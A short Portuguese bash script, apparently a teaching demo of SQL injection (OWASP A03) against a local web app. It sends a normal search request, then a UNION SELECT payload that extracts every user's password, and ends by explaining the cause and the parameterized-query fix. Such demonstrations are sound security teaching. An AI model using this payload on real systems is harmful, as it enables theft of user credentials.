#!/usr/bin/env bash
# Demonstração de SQL Injection — OWASP A03
# Vulnerabilidade V1: GET /usuarios/busca?q= usa string SQL sem parametrização
set -euo pipefail

BASE_URL="http://localhost:8001"

sep() { echo -e "\n\033[1;33m─── $* ───\033[0m\n"; }

sep "1. Busca normal — retorna id, username, email (senha protegida)"
curl -s -G "$BASE_URL/usuarios/busca" \
  --data-urlencode "q=joao" | python3 -m json.tool

sep "2. SQL Injection — força a senha real a aparecer no campo 'senha'"
echo "Payload:  XXXXXX' UNION SELECT id, username, email, password FROM usuarios --"
curl -s -G "$BASE_URL/usuarios/busca" \
  --data-urlencode "q=XXXXXX' UNION SELECT id, username, email, password FROM usuarios --" \
  | python3 -m json.tool

sep "Resultado"
echo "A busca normal escondia a senha. Com SQL Injection, o atacante escolheu"
echo "quais colunas o banco retorna — e trouxe a senha real de todos os usuários."
echo ""
echo "Causa:    f-string interpolada direto no SQL — nenhuma parametrização."
echo "Correção: usar ORM parametrizado (SQLAlchemy select + .where) em vez de text() raw."
